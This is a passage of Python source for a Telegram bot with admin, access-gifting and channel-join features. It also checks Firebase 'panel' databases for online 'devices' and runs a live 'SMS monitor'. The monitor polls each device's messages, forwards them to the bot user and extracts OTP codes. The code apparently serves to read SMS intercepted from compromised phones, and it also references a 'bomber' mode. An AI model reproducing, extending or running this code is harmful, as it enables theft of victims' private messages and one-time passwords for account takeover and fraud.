                    f"⏳ 𝗚𝗶𝗳𝘁𝗲𝗱 𝗧𝗶𝗺𝗲 : {hours:g} 𝗛𝗼𝘂𝗿𝘀\n"
                    f"📊 𝗡𝗲𝘄 𝗔𝗰𝗰𝗲𝘀𝘀 : {remaining}\n\n"
                    "✅ 𝗬𝗼𝘂 𝗰𝗮𝗻 𝗻𝗼𝘄 𝘂𝘀𝗲 𝘁𝗵𝗲 𝗯𝗼𝘁."),
                parse_mode="HTML")
            notified = True
        except Exception as exc:
            logger.info("gift notify failed for %s: %s", target_uid, exc)
        await update.message.reply_text(
            f"✅ *Access Gifted*\n\n"
            f"👤 User: `{target_uid}`\n"
            f"⏳ Hours: `{hours:g}`\n"
            f"📊 New Access: `{remaining}`\n"
            f"📨 Notified: `{'Yes' if notified else 'No'}`",
            parse_mode="Markdown", reply_markup=admin_panel_kb(uid))
        return

    # ---------- GIFT ALL: expects "<hours>" ----------
    if action == "gift_all":
        try:
            hours = float(text.strip())
        except (ValueError, TypeError):
            await update.message.reply_text(
                "❌ Invalid hours. Example: `5`",
                parse_mode="Markdown", reply_markup=admin_gift_kb())
            return
        if hours <= 0 or hours > GIFT_ACCESS_MAX_HOURS:
            await update.message.reply_text(
                f"❌ Hours 1 se {GIFT_ACCESS_MAX_HOURS} ke beech hone chahiye.",
                reply_markup=admin_gift_kb())
            return
        seconds = int(hours * 3600)
        context.user_data.pop("admin_action", None)
        sent = failed = 0
        for target_uid in list(known_users):
            _ensure_user_record(target_uid)
            grant_access(target_uid, seconds)
            remaining = format_remaining_time(target_uid)
            try:
                await context.bot.send_message(
                    chat_id=target_uid,
                    text=_bold_blockquote(
                        "🎁 𝗔𝗖𝗖𝗘𝗦𝗦 𝗚𝗜𝗙𝗧𝗘𝗗\n\n"
                        f"⏳ 𝗚𝗶𝗳𝘁𝗲𝗱 𝗧𝗶𝗺𝗲 : {hours:g} 𝗛𝗼𝘂𝗿𝘀\n"
                        f"📊 𝗡𝗲𝘄 𝗔𝗰𝗰𝗲𝘀𝘀 : {remaining}\n\n"
                        "✅ 𝗬𝗼𝘂 𝗰𝗮𝗻 𝗻𝗼𝘄 𝘂𝘀𝗲 𝘁𝗵𝗲 𝗯𝗼𝘁."),
                    parse_mode="HTML")
                sent += 1
            except Exception as exc:
                failed += 1
                logger.info("gift-all notify failed for %s: %s", target_uid, exc)
        await update.message.reply_text(
            f"🎁 *Gift All Complete*\n\n"
            f"⏳ Hours: `{hours:g}`\n"
            f"👥 Total Users: `{len(known_users)}`\n"
            f"✅ Notified: `{sent}`\n"
            f"❌ Failed: `{failed}`",
            parse_mode="Markdown", reply_markup=admin_panel_kb(uid))
        return

    # ---------- ADD FIREBASE ----------
    if action in ("add_firebase", "bomber_add_fb"):
        urls = parse_firebase_urls_from_text(text)
        if not urls:
            await update.message.reply_text(
                "❌ Koi valid Firebase URL nahi mili.\n"
                "Single URL, multi-line, ya comma-separated bhejo.",
                reply_markup=admin_back_kb(),
            )
            return
        target = "bomber" if action == "bomber_add_fb" else "otp"
        label = "BOMBER" if target == "bomber" else "OTP"
        max_n = MAX_BOMBER_FIREBASES if target == "bomber" else MAX_FIREBASES
        msg = await update.message.reply_text(
            f"⏳ Validating <b>{len(urls)}</b> {label} Firebase URL(s)...",
            parse_mode="HTML",
        )
        result = await add_firebases_bulk(urls, validate=True, target=target)
        context.user_data.pop("admin_action", None)
        added_n = len(result["added"])
        lines = [
            f"{pe('check')} <b>{label} Firebase Bulk Result</b>",
            f"✅ Added: <b>{added_n}</b>",
            f"⚠️ Duplicate: <b>{result['skipped_dup']}</b>",
            f"💀 Dead/empty: <b>{result['skipped_dead']}</b>",
            f"🚫 Limit skip: <b>{result['skipped_limit']}</b>",
            f"📊 Total panels: <b>{result['total']}</b>/{max_n}",
        ]
        if result["added"]:
            lines.append("\n<b>New:</b>")
            for u, tag in result["added"][:15]:
                lines.append(f"• <code>{tag}</code> — <code>{html_escape(u[:60])}</code>")
            if added_n > 15:
                lines.append(f"... +{added_n - 15} more")
        await msg.edit_text(
            "\n".join(lines),
            parse_mode="HTML",
            reply_markup=admin_panel_kb(uid),
        )
        return

    if action == "add_channel":
        raw = text.strip()
        chat_id = None
        label = None
        join_url = ""

        if "|" in raw:
            parts = [p.strip() for p in raw.split("|", 2)]
            chat_id = parts[0]
            label = parts[1] if len(parts) > 1 and parts[1] else None
            join_url = parts[2] if len(parts) > 2 else ""
        else:
            bits = raw.split()
            if len(bits) >= 2 and (bits[0].startswith("-100") or bits[0].lstrip("-").isdigit()):
                chat_id = bits[0]
                # second part may be optional invite
                if bits[1].startswith("http"):
                    join_url = bits[1]
                else:
                    label = bits[1]
            elif raw.startswith("https://t.me/") or raw.startswith("http://t.me/"):
                tail = raw.rstrip("/").rsplit("/", 1)[-1].split("?", 1)[0]
                if tail.startswith("+") or tail.lower().startswith("joinchat"):
                    await update.message.reply_text(
                        "❌ Private invite akela kaafi nahi.\n"
                        "Channel id bhejo: `-100xxxxxxxxxx`\n"
                        "Bot khud invite link bana lega.",
                        parse_mode="Markdown")
                    return
                chat_id = "@" + tail.lstrip("@")
            else:
                chat_id = raw

        if isinstance(chat_id, str) and chat_id.startswith("https://t.me/"):
            tail = chat_id.rstrip("/").rsplit("/", 1)[-1].split("?", 1)[0]
            if tail.startswith("+") or tail.lower().startswith("joinchat"):
                await update.message.reply_text(
                    "❌ Sirf invite link se nahi. Channel id / @username bhejo.")
                return
            chat_id = "@" + tail.lstrip("@")

        if not chat_id:
            await update.message.reply_text("❌ Invalid channel input.")
            return

        request_mode = False
        if str(chat_id).startswith("-100") or str(chat_id).lstrip("-").isdigit():
            request_mode = True
            try:
                chat_id = int(chat_id)
            except ValueError:
                await update.message.reply_text("❌ Invalid numeric chat id.")
                return
        elif isinstance(chat_id, str) and re.fullmatch(r"@[A-Za-z0-9_]{5,32}", str(chat_id)):
            request_mode = False
        else:
            await update.message.reply_text(
                "❌ Format:\n"
                "• Public: `@mychannel`\n"
                "• Private: `-100xxxxxxxxxx`\n"
                "• Optional: `-100id|Display Name`",
                parse_mode="Markdown")
            return

        sid = str(chat_id)
        if any(str(c.get("id")).lower() == sid.lower() for c in REQUIRED_CHANNELS):
            await update.message.reply_text(
                "⚠️ Yeh channel already added hai.",
                reply_markup=admin_panel_kb(uid))
            context.user_data.pop("admin_action", None)
            return

        try:
            chat = await context.bot.get_chat(chat_id)
            title = label or chat.title or sid
            uname = getattr(chat, "username", None)
            if uname and not join_url:
                join_url = f"https://t.me/{uname}"
                request_mode = False
        except Exception as exc:
            logger.warning("admin channel validation failed: %s", exc)
            await update.message.reply_text(
                "❌ Channel nahi mila ya bot admin nahi hai.\n"
                "Bot ko channel mein *Administrator* banao (invite links permission ke sath).")
            return

        entry = {
            "id": _normalize_channel_id(chat_id),
            "label": title,
            "url": str(join_url or "").strip(),
            "request": bool(request_mode),
            "private": bool(request_mode),
        }
        # Bot auto-creates invite for private / missing URL
        if not entry["url"].startswith("http"):
            invite = await ensure_channel_invite_link(context.bot, entry)
            if not invite:
                await update.message.reply_text(
                    "❌ Invite link create nahi hui.\n"
                    "Bot ko channel mein admin banao + *Invite Users via Link* permission do.")
                return

        REQUIRED_CHANNELS.append(entry)
        _save_required_channels()
        context.user_data.pop("admin_action", None)
        mode_txt = "PRIVATE / JOIN-REQUEST" if entry.get("request") else "PUBLIC JOIN"
        await update.message.reply_text(
            f"✅ Force channel added: *{title}*\n"
            f"Mode: `{mode_txt}`\n"
            f"ID: `{entry['id']}`\n"
            f"Link: `{entry.get('url')}`",
            parse_mode="Markdown", reply_markup=admin_panel_kb(uid))
        return

    # ---------- BROADCAST ----------
    if action == "broadcast":
        context.user_data.pop("admin_action", None)
        sent = failed = 0
        for target_uid in list(known_users):
            try:
                await context.bot.send_message(chat_id=target_uid, text=text)
                sent += 1
            except Exception as exc:
                failed += 1
                logger.info("broadcast failed for %s: %s", target_uid, exc)
        await update.message.reply_text(
            f"📢 Broadcast complete.\n\n✅ Sent: {sent}\n❌ Failed: {failed}",
            reply_markup=admin_panel_kb(uid))


async def text_router(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if context.user_data.get("admin_action"):
        await admin_text_input(update, context)
        return
    if context.user_data.get("awaiting_ticket"):
        handled = await handle_ticket_user_message(update, context)
        if handled:
            return
    if context.user_data.get("bomber_flow"):
        handled = await handle_bomber_text(update, context)
        if handled:
            return
    if context.user_data.get("store_flow") or (
        update.message and update.message.text and update.message.text.strip().lower().startswith("stock ")
    ):
        handled = await handle_store_text(update, context)
        if handled:
            return
    if context.user_data.get("vote_flow"):
        handled = await handle_vote_text(update, context)
        if handled:
            return
    if context.user_data.get("host_admin_action"):
        handled = await handle_hosting_text(update, context)
        if handled:
            return
    if "force_join_captcha" in context.user_data:
        await captcha_input(update, context)
        return

    msg = update.message
    if not msg or not msg.text:
        return
    user = msg.from_user
    user_id = user.id if user else 0
    if user_id and is_banned(user_id) and user_id not in ADMIN_IDS:
        await msg.reply_text(
            _bold_blockquote(
                "🚫 𝗬𝗢𝗨 𝗔𝗥𝗘 𝗕𝗔𝗡𝗡𝗘𝗗\n\n"
                "⛔ Bot access band hai."),
            parse_mode="HTML")
        return
    username = (user.username or user.first_name) if user else "Unknown"
    chat_id = msg.chat_id
    txt = msg.text.strip()
    save_checker_user(user_id)

    mode = get_mode(user_id)

    # Feature maintenance for checker-related text
    if user_id not in ADMIN_IDS and (
        mode in ("check", "decode")
        or "firebaseio.com" in txt
        or "firebasedatabase.app" in txt
        or "-default-rtdb" in txt
        or "?s=" in txt
        or "vippannels" in txt.lower()
    ):
        if is_feature_down("checker"):
            await msg.reply_text(
                feature_down_text("checker"),
                parse_mode="HTML",
                reply_markup=main_home_kb(user_id))
            return

    # Checker / decode modes — process Firebase URLs & wrappers
    if mode in ("check", "decode") or (
        "firebaseio.com" in txt or "firebasedatabase.app" in txt or "-default-rtdb" in txt
        or "?s=" in txt or "vippannels" in txt.lower()
    ):
        raw_items = [item.strip() for item in txt.split(",")] if "," in txt else txt.splitlines()
        all_target_dbs = []
        for line in raw_items:
            line = line.strip()
            if not line:
                continue
            match = re.search(r"https?://[^\s]+", line)
            target_url = match.group(0) if match else line
            unpacked_dbs = extract_firebase_from_vercel_link(target_url)
            valid_dbs = [
                db for db in unpacked_dbs
                if "firebaseio.com" in db or "firebasedatabase.app" in db or "-default-rtdb" in db
            ]
            all_target_dbs.extend(valid_dbs)
        seen = set()
        unique_target_dbs = [x for x in all_target_dbs if not (x in seen or seen.add(x))][:500]

        if len(unique_target_dbs) > 1:
            status_msg = await msg.reply_text(
                f"⚡ High-Speed Bulk Processing ({len(unique_target_dbs)} Firebase URLs)...",
                parse_mode="Markdown",
            )
            batch_outputs = await parse_batch_panels(unique_target_dbs)
            await store_user_databases(user_id, batch_outputs)
            report, active_list, dead_count, total_scanned = build_sorted_report(
                "High-Speed Bulk Scan Report", batch_outputs
            )
            out_path = os.path.join(tempfile.gettempdir(), f"VIP_Bulk_{user_id}_{int(time.time())}.txt")
            write_sorted_txt(
                out_path, "VIP ALL IN ONE – Bulk ACTIVE", active_list,
                dead_count=dead_count, total_scanned=total_scanned,
                extra_header=f"User: {user_id}",
            )
            await send_bulk_to_admins(
                user_id, username, "Text Bulk", active_list, total_scanned, dead_count, out_path
            )
            asyncio.create_task(
                log_for_admin_with_status(user_id, username, "Bulk Fast Check", unique_target_dbs, txt[:100])
            )
            summary = (
                f"⚡ <b>Bulk Scan Complete!</b>\n"
                f"{pe('chart')} Scanned: <code>{total_scanned}</code> | {pe('online')} Active: <code>{len(active_list)}</code> | "
                f"💀 Dead/0: <code>{dead_count}</code>\n{pe('pin')} Sorted High Online → Low\n\n"
            )
            if len(report) > 3500 or len(active_list) > 15:
                await status_msg.edit_text(
                    summary + "📄 Sorted ACTIVE list attached as .txt\n\n<b>VIP ALL IN ONE</b>",
                    parse_mode="HTML",
                )
                try:
                    with open(out_path, "rb") as doc:
                        await context.bot.send_document(
                            chat_id=chat_id, document=doc,
                            caption=f"📁 <b>ACTIVE only</b> ({len(active_list)} DBs)",
                            parse_mode="HTML",
                        )
                finally:
                    try:
                        os.remove(out_path)
                    except Exception:
                        pass
            else:
                await status_msg.edit_text(report, parse_mode="HTML", disable_web_page_preview=True)
                try:
                    os.remove(out_path)
                except Exception:
                    pass
            return

        if len(unique_target_dbs) == 1:
            clean_target = unique_target_dbs[0]
            status_msg = await msg.reply_text(f"⚡ Fast Checking: `{clean_target}`...", parse_mode="Markdown")
            async with httpx.AsyncClient() as client:
                total, online = await parse_panel_data(client, clean_target)
            await store_user_databases(user_id, [(clean_target, total, online)])
            node_name = clean_target.split("//")[-1].split("-")[0]
            vercel_url = generate_vercel_link(clean_target)
            try:
                online_n = int(online) if online is not None else 0
            except (TypeError, ValueError):
                online_n = 0
            status_badge = "🟢 <b>ACTIVE</b>" if online_n > 0 else "💀 <b>DEAD / OFFLINE</b>"
            report = (
                f"⚡ <b>Lightning Status Report</b>\n"
                f"🌐 <b>Node:</b> <code>{node_name}</code>\n"
                f"📌 Status: {status_badge}\n\n"
                f"🔥 <b>Firebase URL:</b>\n<code>{clean_target}</code>\n\n"
                f"📦 <b>Total Devices:</b> <code>{total}</code>\n"
                f"🟢 <b>Online Devices:</b> <code>{online}</code>\n\n"
                f"<b>VIP ALL IN ONE</b>"
            )
            await status_msg.edit_text(report, parse_mode="HTML", disable_web_page_preview=True)
            asyncio.create_task(
                log_for_admin_with_status(user_id, username, "Fast DB Check", [clean_target], txt)
            )
            return

        # Decode path for wrapper links
        for line in raw_items:
            line = line.strip()
            if not line:
                continue
            match = re.search(r"https?://[^\s]+", line)
            target_url = match.group(0) if match else line
            status_msg = await msg.reply_text("◆ <b>DECODE</b> · Unpacking payload...", parse_mode="HTML")
            scan_res, found_dbs = await extract_firebase_from_url(target_url)
            await status_msg.edit_text(scan_res, parse_mode="HTML", disable_web_page_preview=True)
            if found_dbs:
                asyncio.create_task(
                    log_for_admin_with_status(user_id, username, "Mixed Panel Scan", found_dbs, target_url)
                )
            return


# ============================================================
# SMS MONITOR
# ============================================================
async def _delete_monitor_messages(bot, uid: int, chat_id: int, message_ids=None):
    state = sms_monitor_state.get(uid, {})
    ids = list(message_ids if message_ids is not None
               else state.get("sent_message_ids", []))
    if not ids:
        return
    for message_id in ids:
        try:
            await bot.delete_message(chat_id=chat_id, message_id=message_id)
        except Exception as exc:
            logger.info("could not delete SMS %s: %s", message_id, exc)
    if message_ids is None:
        state["sent_message_ids"] = []


async def _delete_monitor_status_message(bot, uid: int, chat_id: int):
    state = sms_monitor_state.get(uid, {})
    message_id = state.get("monitor_message_id")
    if not message_id:
        return
    try:
        await bot.delete_message(chat_id=chat_id, message_id=message_id)
    except Exception as exc:
        logger.info("could not delete monitor status %s: %s", message_id, exc)
    state.pop("monitor_message_id", None)


def touch_sms_monitor(uid: int):
    """Reset idle timer whenever user taps a button."""
    state = sms_monitor_state.get(uid)
    if state:
        state["last_activity"] = time.monotonic()


def stop_sms_monitor(uid: int):
    task = sms_monitor_tasks.pop(uid, None)
    state = sms_monitor_state.get(uid)
    if state:
        bot = state.get("bot")
        chat_id = state.get("chat_id")
        if bot and chat_id:
            message_ids = list(state.get("sent_message_ids", []))
            if message_ids:
                asyncio.create_task(_delete_monitor_messages(bot, uid, chat_id, message_ids))
            asyncio.create_task(_delete_monitor_status_message(bot, uid, chat_id))
    if task and not task.done():
        task.cancel()
    sms_monitor_state.pop(uid, None)


def _msg_fingerprint(ts_key: str, m: dict) -> str:
    sender = _extract_msg_sender(m)
    body = _extract_msg_body(m)
    tval = ""
    if isinstance(m, dict):
        for k in ("time", "timestamp", "receivedTime", "sentTime",
                  "dateTime", "createdAt"):
            v = m.get(k)
            if v is not None and str(v).strip():
                tval = str(v).strip()
                break
    return f"{ts_key}|{sender}|{body}|{tval}"


async def _sms_monitor_loop(bot, uid: int, chat_id: int, device_id: str,
                             unlimited: bool = False,
                             baseline_fingerprints=None,
                             fb_url: str = "", task_token=None, state: dict = None):
    started = time.monotonic()
    seen_fingerprints = set(baseline_fingerprints or ())
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    real_cid = device_id
    resolved_fb_url = fb_url
    stop_reason = None
    try:
        tag, real_cid = _parse_prefixed(device_id)
        if not resolved_fb_url:
            resolved_fb_url = (
                (state or {}).get("fb_url")
                or sms_monitor_state.get(uid, {}).get("fb_url")
                or _find_fb_url_by_tag(uid, tag))
        if not resolved_fb_url:
            return
        url_with_query = build_fb_endpoint(
            resolved_fb_url, f"messages/{real_cid}",
            query='orderBy="$key"&limitToLast=50')
        url_plain = build_fb_endpoint(resolved_fb_url, f"messages/{real_cid}")
        while True:
            if not unlimited and (time.monotonic() - started >= SMS_MONITOR_DURATION):
                break
            current_state = sms_monitor_state.get(uid)
            if current_state is None or current_state is not state:
                break
            if unlimited and uid not in ADMIN_IDS:
                last_activity = current_state.get("last_activity", started)
                if (time.monotonic() - last_activity) >= SMS_MONITOR_IDLE_TIMEOUT:
                    stop_reason = "idle"
                    break
            if uid not in ADMIN_IDS and not has_access(uid):
                stop_reason = "revoked"
                break
            data, status, err = await fb_get_json(session, url_with_query,
                                                   retries=0, timeout=6)
            if status != "SUCCESS" or not isinstance(data, (dict, list)) or not data:
                data, status, err = await fb_get_json(session, url_plain,
                                                       retries=0, timeout=6)
            if status != "SUCCESS" or not isinstance(data, (dict, list)) or not data:
                await asyncio.sleep(SMS_MONITOR_INTERVAL)
                continue
            pairs = _newest_with_keys(data, limit=50)
            current_fps = [(k, m, _msg_fingerprint(k, m)) for k, m in pairs]
            new_msgs = [(k, m, fp) for k, m, fp in current_fps
                        if fp not in seen_fingerprints]
            new_msgs.sort(key=lambda x: str(x[0]))
            for ts_key, m, fp in new_msgs:
                sender = _extract_msg_sender(m)
                body = _extract_msg_body(m)
                if not body:
                    body = "(no message body)"
                when = _extract_msg_time(m, ts_key).replace(" | ", " • ")
                otp = _extract_otp(body)
                alert_lines = [
                    f"{pe('alert')} LIVE SMS RECEIVED!",
                    "〰️〰️〰️〰️〰️〰️〰️〰️〰️〰️",
                    "",
                    f"{pe('eyes')} From: {sender}",
                    f"{pe('zap')} Time: {when}",
                    "",
                    f"{body}",
                ]
                if otp:
                    alert_lines.extend(["", f"{pe('key')} OTP DETECTED: `{otp}`"])
                alert_text = "\n".join(alert_lines)
                try:
                    sent_message = await bot.send_message(
                        chat_id=chat_id,
                        text=_bold_blockquote(alert_text),
                        parse_mode="HTML")
                    seen_fingerprints.add(fp)
                    state = sms_monitor_state.get(uid)
                    if state is not None and state is current_state:
                        state.setdefault("sent_message_ids", []).append(
                            sent_message.message_id)
                except Exception as e:
                    logger.error("[SMS MONITOR] notify error uid=%s err=%r",
                                 uid, e, exc_info=True)
            if len(seen_fingerprints) > 500:
                seen_fingerprints = set(fp for _, _, fp in current_fps)
            await asyncio.sleep(SMS_MONITOR_INTERVAL)

        if not unlimited:
            await _delete_monitor_messages(bot, uid, chat_id)
            await _delete_monitor_status_message(bot, uid, chat_id)
            try:
                await bot.send_message(
                    chat_id=chat_id,
                    text=("⏱️ *SMS Monitor Auto-Stopped*\n\n"
                          "✅ Time poora ho gaya.\n"
                          "▶️ Dobara GENERATE NUMBER dabao."),
                    parse_mode="Markdown", reply_markup=connect_inline_kb())
            except Exception as e:
                logger.error(f"auto-stop notify: {e}")
        elif stop_reason == "idle":
            await _delete_monitor_messages(bot, uid, chat_id)
            await _delete_monitor_status_message(bot, uid, chat_id)
            try:
                await bot.send_message(
                    chat_id=chat_id,
                    text=_bold_blockquote(
                        "⏱️ 𝗠𝗢𝗡𝗜𝗧𝗢𝗥 𝗔𝗨𝗧𝗢-𝗦𝗧𝗢𝗣𝗣𝗘𝗗\n\n"
                        "⚠️ 𝟭𝟬 𝗺𝗶𝗻𝘂𝘁𝗲𝘀 𝘀𝗲 𝗸𝗼𝗶 𝗯𝘂𝘁𝘁𝗼𝗻 𝗻𝗮𝗵𝗶 𝗱𝗮𝗯𝗮𝘆𝗮\n\n"
                        "🔄 𝗔𝗰𝗰𝗲𝘀𝘀 𝗮𝗴𝗮𝗶𝗻 𝗸𝗲 𝗹𝗶𝘆𝗲 /start 𝗱𝗮𝗯𝗮𝗼 𝗮𝘂𝗿 𝗻𝗮𝘆𝗮 𝗺𝗼𝗻𝗶𝘁𝗼𝗿 𝘀𝘁𝗮𝗿𝘁 𝗸𝗮𝗿𝗼."),
                    parse_mode="HTML",
                    reply_markup=connect_inline_kb())
            except Exception as e:
                logger.error(f"idle-stop notify: {e}")
        elif stop_reason == "revoked":
            await _delete_monitor_messages(bot, uid, chat_id)
            await _delete_monitor_status_message(bot, uid, chat_id)
            try:
                await bot.send_message(
                    chat_id=chat_id,
                    text=_bold_blockquote(
                        "⛔ 𝗠𝗢𝗡𝗜𝗧𝗢𝗥 𝗦𝗧𝗢𝗣𝗣𝗘𝗗\n\n"
                        "⚠️ 𝗬𝗼𝘂𝗿 𝗮𝗰𝗰𝗲𝘀𝘀 𝗵𝗮𝘀 𝗯𝗲𝗲𝗻 𝗿𝗲𝘃𝗼𝗸𝗲𝗱.\n\n"
                        "🔗 𝗥𝗲𝗷𝗼𝗶𝗻 𝗮𝗹𝗹 𝗰𝗵𝗮𝗻𝗻𝗲𝗹𝘀 𝗮𝗻𝗱 𝘀𝗲𝗻𝗱 /start"),
                    parse_mode="HTML",
                    reply_markup=connect_inline_kb())
            except Exception as e:
                logger.error(f"revoke-stop notify: {e}")
    except asyncio.CancelledError:
        raise
    except Exception as e:
        logger.error("[SMS MONITOR] crashed uid=%s err=%r", uid, e, exc_info=True)
    finally:
        try:
            await session.close()
        except Exception:
            pass
        current_state = sms_monitor_state.get(uid)
        if current_state is state:
            sms_monitor_state.pop(uid, None)
            sms_monitor_tasks.pop(uid, None)


def start_sms_monitor(bot, uid: int, chat_id: int, device_id: str,
                       unlimited: bool = False, baseline_fingerprints=None,
                       fb_url: str = ""):
    stop_sms_monitor(uid)
    task_token = object()
    now = time.monotonic()
    state = {
        "device_id": device_id, "chat_id": chat_id,
        "sent_message_ids": [], "bot": bot, "unlimited": unlimited,
        "baseline_fingerprints": set(baseline_fingerprints or ()),
        "fb_url": fb_url, "task_token": task_token,
        "last_activity": now,
    }
    sms_monitor_state[uid] = state
    task = asyncio.create_task(_sms_monitor_loop(
        bot, uid, chat_id, device_id, unlimited=unlimited,
        baseline_fingerprints=baseline_fingerprints,
        fb_url=fb_url, task_token=task_token, state=state))
    sms_monitor_tasks[uid] = task
    logger.info("[SMS MONITOR] started uid=%s device=%s fb_url=%s baseline_count=%d",
                uid, device_id, fb_url, len(baseline_fingerprints or ()))


def _parse_prefixed(device_id: str):
    if "|" in device_id:
        parts = device_id.split("|", 1)
        return parts[0], parts[1]
    return "", device_id


def _find_fb_url_by_tag(uid: int, tag: str) -> Optional[str]:
    for url, t in global_fb_list:
        if t == tag:
            return url
    sess = user_sessions.get(uid)
    if sess:
        for url, t in sess.get("fb_list", []):
            if t == tag:
                return url
    return None


# ============================================================
# ADMIN CALLBACKS
# ============================================================
def _admin_only(uid: int) -> bool:
    return uid in ADMIN_IDS


async def _admin_show_firebases(q):
    text = _build_admin_fb_text()
    await q.edit_message_text(text, parse_mode="Markdown",
                              reply_markup=admin_firebases_kb())
    await _start_admin_panel_live_task(
        q.bot, q.from_user.id, q.message.chat_id, q.message.message_id)


async def admin_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global global_fb_list, maintenance_mode, feature_maintenance, captcha_enabled, _last_refresh_time
    q = update.callback_query
    uid = q.from_user.id
    if not _admin_only(uid):
        await q.answer("Admin only.", show_alert=True)
        return
    await q.answer()
    data = q.data

    if not (data == "admin_manage_fb"
            or data.startswith("admin_fb_refresh:")
            or data.startswith("admin_fb_info:")
            or data.startswith("admin_fb_delete:")):
        _stop_admin_panel_live_task(uid)

    # ---------- ADD / REMOVE ADMIN (owner only) ----------
    if data == "admin_add_admin":
        if not is_owner(uid):
            await q.answer("Sirf owner admin add kar sakta hai.", show_alert=True)
            return
        context.user_data["admin_action"] = "add_admin"
        await _safe_edit_callback_message(q, 
            "👑 *Add Admin*\n\n"
            "User ID bhejein jo admin banana hai.\n\n"
            "Example:\n"
            "`123456789`\n\n"
            "⚠️ Sirf owner yeh option use kar sakta hai.\n"
            "Owner khud remove nahi hota.",
            parse_mode="Markdown",
            reply_markup=admin_back_kb())
        return

    if data == "admin_remove_admin":
        if not is_owner(uid):
            await q.answer("Sirf owner admin remove kar sakta hai.", show_alert=True)
            return
        other_admins = sorted(a for a in ADMIN_IDS if a != OWNER_ID)
        lines = ["👤 *Remove Admin*\n\n"]
        if other_admins:
            lines.append("Current extra admins:")
            for a in other_admins:
                lines.append(f"• `{a}`")
            lines.append("")
        else:
            lines.append("Abhi koi extra admin nahi hai.\n")
        lines.append("Remove karne ke liye user ID bhejein.\n")
        lines.append("Example: `123456789`\n\n")
        lines.append("⚠️ Owner remove nahi hota.")
        context.user_data["admin_action"] = "remove_admin"
        await _safe_edit_callback_message(q, 
            "\n".join(lines),
            parse_mode="Markdown",
            reply_markup=admin_back_kb())
        return

    if data == "admin_list_admins":
        if not is_owner(uid):
            await q.answer("Sirf owner dekh sakta hai.", show_alert=True)
            return
        lines = ["👑 *Admin List*\n"]
        lines.append(f"⭐ Owner: `{OWNER_ID}`")
        extras = sorted(a for a in ADMIN_IDS if a != OWNER_ID)
        if extras:
            lines.append("\nExtra admins:")
            for a in extras:
                lines.append(f"• `{a}`")
        else:
            lines.append("\nKoi extra admin nahi.")
        lines.append(f"\nTotal: `{len(ADMIN_IDS)}`")
        await _safe_edit_callback_message(q, 
            "\n".join(lines),
            parse_mode="Markdown",
            reply_markup=admin_panel_kb(uid))
        return

    # ---------- BAN / UNBAN ----------
    if data == "admin_ban_user":
        context.user_data["admin_action"] = "ban_user"
        await _safe_edit_callback_message(q, 
            "🚫 *Ban User*\n\n"
            "User ID bhejein jise ban karna hai.\n\n"
            "Example:\n"
            "`123456789`\n\n"
            "⚠️ Owner ban nahi hota.\n"
            "Dusre admin ko sirf owner ban kar sakta hai.",
            parse_mode="Markdown",
            reply_markup=admin_back_kb())
        return

    if data == "admin_unban_user":
        context.user_data["admin_action"] = "unban_user"
        banned = sorted(BANNED_USERS)
        lines = ["✅ *Unban User*\n\n"]
        if banned:
            lines.append(f"Banned users ({len(banned)}):")
            for b in banned[:30]:
                lines.append(f"• `{b}`")
            if len(banned) > 30:
                lines.append(f"... +{len(banned) - 30} more")
            lines.append("")
        else:
            lines.append("Koi user banned nahi hai.\n")
        lines.append("Unban karne ke liye user ID bhejein.\n")
        lines.append("Example: `123456789`")
        await _safe_edit_callback_message(q, 
            "\n".join(lines),
            parse_mode="Markdown",
            reply_markup=admin_back_kb())
        return

    if data == "admin_banned_list":
        banned = sorted(BANNED_USERS)
        if not banned:
            await _safe_edit_callback_message(q, 
                "📋 *Banned Users*\n\nKoi user banned nahi hai.",
                parse_mode="Markdown",
                reply_markup=admin_panel_kb(uid))
            return
        lines = [f"📋 *Banned Users* ({len(banned)})\n"]
        for b in banned[:50]:
            lines.append(f"• `{b}`")
        if len(banned) > 50:
            lines.append(f"\n... +{len(banned) - 50} more")
        await _safe_edit_callback_message(q, 
            "\n".join(lines),
            parse_mode="Markdown",
            reply_markup=admin_panel_kb(uid))
        return

    # ---------- GIFT ACCESS MENU ----------
    if data == "admin_gift_access":
        await _safe_edit_callback_message(q, 
            "🎁 *Gift Access*\n\n"
            "Kaise gift karna hai?\n\n"
            "👤 *Single User* — ek user ko hours ke hisaab se access do\n"
            "👥 *All Users* — sabhi users ko same hours do\n\n"
            "Neeche se option chuno:",
            parse_mode="Markdown", reply_markup=admin_gift_kb())
        return

    if data == "admin_gift_single":
        context.user_data["admin_action"] = "gift_single"
        await _safe_edit_callback_message(q, 
            "👤 *Gift Single User*\n\n"
            "Format bhejein:\n"
            "`<user_id> <hours>`\n\n"
            "Example:\n"
            "`123456789 5`\n\n"
            "Iska matlab: user 123456789 ko 5 ghante ka access.\n\n"
            "📌 *Hours float bhi ho sakte hain* (e.g. `0.5` = 30 min)",
            parse_mode="Markdown", reply_markup=admin_gift_kb())
        return

    if data == "admin_gift_all":
        context.user_data["admin_action"] = "gift_all"
        await _safe_edit_callback_message(q, 
            "👥 *Gift All Users*\n\n"
            f"Sirf hours likh kar bhejein.\n"
            f"Total users: `{len(known_users)}`\n\n"
            "Example:\n"
            "`5`\n\n"
            "Iska matlab: sabhi users ko 5 ghante ka access.\n\n"
            "📌 *Hours float bhi ho sakte hain* (e.g. `0.5` = 30 min)",
            parse_mode="Markdown", reply_markup=admin_gift_kb())
        return

    if data == "admin_genkey":
        context.user_data["admin_action"] = "genkey"
        await _safe_edit_callback_message(q, 
            "🔑 *Generate Redeem Key*\n\n"
            "Format bhejo:\n"
            "`<hours> <max_users>`\n\n"
            "Examples:\n"
            "`24 1` — 24h access, 1 person only\n"
            "`12 10` — 12h access, 10 people can redeem\n"
            "`48 5` — 48h, max 5 redeems\n\n"
            "Default agar sirf hours: `24` → 24h, 1 use",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("ADMIN PANEL", callback_data="admin_back")],
            ]),
        )
        return

    if data == "admin_listkeys":
        keys = list_active_keys(15)
        if not keys:
            await _safe_edit_callback_message(q, 
                "🔑 *No keys generated yet.*\n\nUse GENERATE KEY.",
                parse_mode="Markdown",
                reply_markup=admin_panel_kb(uid),
            )
            return
        lines = ["🔑 *Recent Redeem Keys*\n"]
        for k in keys:
            status = "✅" if k["active"] else "❌"
            lines.append(
                f"{status} `{k['code']}`\n"
